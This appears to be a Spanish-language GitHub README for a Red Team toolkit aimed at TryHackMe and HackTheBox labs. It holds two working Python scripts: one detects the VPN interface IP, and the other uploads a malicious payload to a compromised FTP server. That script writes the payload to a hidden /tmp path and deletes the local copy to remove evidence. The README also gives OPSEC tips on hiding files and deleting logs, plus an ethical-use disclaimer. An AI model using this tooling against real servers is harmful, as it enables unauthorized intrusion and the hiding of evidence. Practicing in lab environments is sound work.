
# 📜 Autopwned-py

---

## 🔍 **Descripción General**
Script de automatización para la identificación dinámica de interfaces de red (especialmente `tun0` en entornos VPN como TryHackMe o HackTheBox) y despliegue de payloads en servidores FTP comprometidos. Diseñado para operaciones de **Red Team** con enfoque en **OPSEC** y robustez profesional.

---

## 📁 **Estructura del Repositorio**
```
📂 rearme/
├── 📄 get_tun0_ip.py          # Detección dinámica de IP de interfaz VPN
├── 📄 pwn_ftp_upload.py       # Despliegue automatizado de payloads via FTP
└── 📄 README.md               # Documentación técnica (este archivo)
```

---

## 🚀 **Scripts Incluidos**

---

### 1️⃣ **`get_tun0_ip.py`** – *Detección Dinámica de Interfaces*
**Objetivo**: Identificar la IP de la interfaz `tun0` (o cualquier otra) sin depender de posiciones fijas en la lista de interfaces.

#### 🔧 **Características Élite**:
✅ **Búsqueda por nombre**: Busca `tun0` en todas las interfaces disponibles.
✅ **Manejo de errores**: Detecta si la VPN está desconectada o la interfaz no existe.
✅ **Tipado estricto**: Usa `Optional[str]` para claridad en el código.
✅ **Constantes legibles**: `netifaces.AF_INET` en lugar de números mágicos.

#### 📜 **Código**:
```python
import netifaces
import sys
from typing import Optional

def get_interface_ip(iface_name: str = "tun0") -> Optional[str]:
    """Busca dinámicamente la IP de una interfaz específica."""
    try:
        interfaces = netifaces.interfaces()

        if iface_name not in interfaces:
            print(f"[-] Error: Interfaz {iface_name} no encontrada. ¿Está activa la VPN?")
            return None

        addresses = netifaces.ifaddresses(iface_name)
        if netifaces.AF_INET in addresses:
            ip = addresses[netifaces.AF_INET][0]['addr']
            print(f"[+] Local IP ({iface_name}): {ip}")
            return ip

        print(f"[-] La interfaz {iface_name} no tiene una dirección IPv4 asignada.")
        return None

    except Exception as e:
        print(f"[!] Error inesperado: {e}")
        return None

if __name__ == "__main__":
    target_ip = input("🎯 IP de la Víctima: ")
    local_ip = get_interface_ip("tun0")  # Cambiar a 'eth0' o 'wlan0' si no usas VPN

    if not local_ip:
        sys.exit(1)
```

---

### 2️⃣ **`pwn_ftp_upload.py`** – *Despliegue de Payloads via FTP*
**Objetivo**: Subir un script malicioso (`clown.sh`) a un servidor FTP comprometido con manejo seguro de credenciales y limpieza de evidencia.

#### 🔧 **Características Élite**:
✅ **Logging profesional**: Usa `logging` en lugar de `print` para redirigir logs a archivos o sistemas de monitoreo.
✅ **Credenciales seguras**: Soporte para login anónimo o con credenciales.
✅ **OPSEC avanzada**: Ruta remota `/tmp/.hidden_script.sh` (archivo oculto y en `/tmp`).
✅ **Gestión de contexto**: Conexión FTP cerrada automáticamente incluso en errores.
✅ **Eliminación local**: Borra el payload después de subirlo para evitar huellas.

#### 📜 **Código**:
```python
from ftplib import FTP
import os
import logging

# Configuración de logs profesional
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')

def pwn_ftp_upload(host: str, l_file: str, r_path: str, user: str = "anonymous", passwd: str = ""):
    """Entrega de payload automatizada con gestión de errores avanzada."""
    if not os.path.exists(l_file):
        logging.error(f"Payload local {l_file} no encontrado.")
        return False

    try:
        logging.info(f"[*] Conectando a {host}...")
        with FTP(host) as ftp:
            ftp.login(user=user, passwd=passwd)

            with open(l_file, 'rb') as f:
                ftp.storbinary(f'STOR {r_path}', f)

            logging.info(f"[+] Payload '{l_file}' desplegado en '{r_path}'")
            os.remove(l_file)
            logging.info("[*] Evidencia local eliminada.")
            return True

    except Exception as e:
        logging.error(f"[!] Fallo en el despliegue: {e}")
        return False

if __name__ == "__main__":
    TARGET = "192.168.1.50"  # Ejemplo (reemplazar con IP de la víctima)
    payload = "clown.sh"
    remote_dest = "/tmp/.hidden_script.sh"  # Ruta más discreta

    pwn_ftp_upload(TARGET, payload, remote_dest)
```

---

## 🛡️ **Recomendaciones de Uso**
1. **Integración con otros scripts**:
   - Usa `get_tun0_ip.py` para obtener la IP local antes de ejecutar `pwn_ftp_upload.py`.
   - Ejemplo de flujo:
     ```bash
     python3 get_tun0_ip.py
     python3 pwn_ftp_upload.py
     ```

2. **Personalización**:
   - Para entornos sin VPN, cambia `tun0` por `eth0` o `wlan0` en `get_tun0_ip.py`.
   - Para servidores FTP con credenciales, modifica los parámetros `user` y `passwd` en `pwn_ftp_upload.py`.

3. **OPSEC**:
   - Evita rutas obvias como `/scripts/`. Usa `/tmp/.hidden_*`.
   - Borra logs locales después de la operación.

4. **Pruebas en entornos controlados**:
   - Usa máquinas virtuales (VMs) en entornos como VirtualBox o VMware para probar estos scripts.

---

## ⚠️ **Advertencias**
- **Uso ético**: Este material es para fines educativos y de auditoría ética. **No lo uses contra sistemas sin autorización expresa**.
- **Legalidad**: El uso no autorizado de estas herramientas puede violar leyes como la **Ley de Fraude y Abuso Informático (CFAA)** en EE.UU. o el **Código Penal (Art. 197)** en España.
- **Responsabilidad**: El autor no se hace responsable del mal uso de estos scripts.

---
## 🔗 **Enlaces Relacionados**
- [TryHackMe](https://tryhackme.com) – Laboratorios para practicar.
- [HackTheBox](https://www.hackthebox.com) – Máquinas vulnerables para entrenamiento.
- [ISC2](https://www.isc2.org) – Certificaciones en ciberseguridad.

---
**💀 Hecho con código limpio y malas intenciones (en entornos controlados).**
*Usa el código con precaución.*
